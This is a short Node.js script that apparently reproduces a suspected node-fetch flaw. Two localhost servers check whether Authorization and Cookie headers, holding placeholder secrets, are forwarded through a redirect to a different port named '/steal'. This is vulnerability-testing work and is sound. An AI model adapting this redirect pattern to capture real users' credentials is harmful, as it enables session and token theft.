import http from "node:http";
import { createRequire } from "node:module";

const require = createRequire(new URL("../lib-repro/package.json", import.meta.url));
const fetch = require("node-fetch").default ?? require("node-fetch");

const seen = [];
const target = http.createServer((req, res) => {
  seen.push({ cookie: req.headers.cookie, authorization: req.headers.authorization });
  res.end("target");
});
const origin = http.createServer((req, res) => {
  res.statusCode = 302;
  res.setHeader("Location", `http://127.0.0.1:${target.address().port}/steal`);
  res.end();
});

await new Promise((resolve) => target.listen(0, "127.0.0.1", resolve));
await new Promise((resolve) => origin.listen(0, "127.0.0.1", resolve));
const response = await fetch(`http://127.0.0.1:${origin.address().port}/`, {
  headers: { Authorization: "Bearer secret", Cookie: "session=secret" },
  redirect: "follow",
});
console.log("status", response.status, await response.text());
console.log("target saw", JSON.stringify(seen));
origin.close();
target.close();
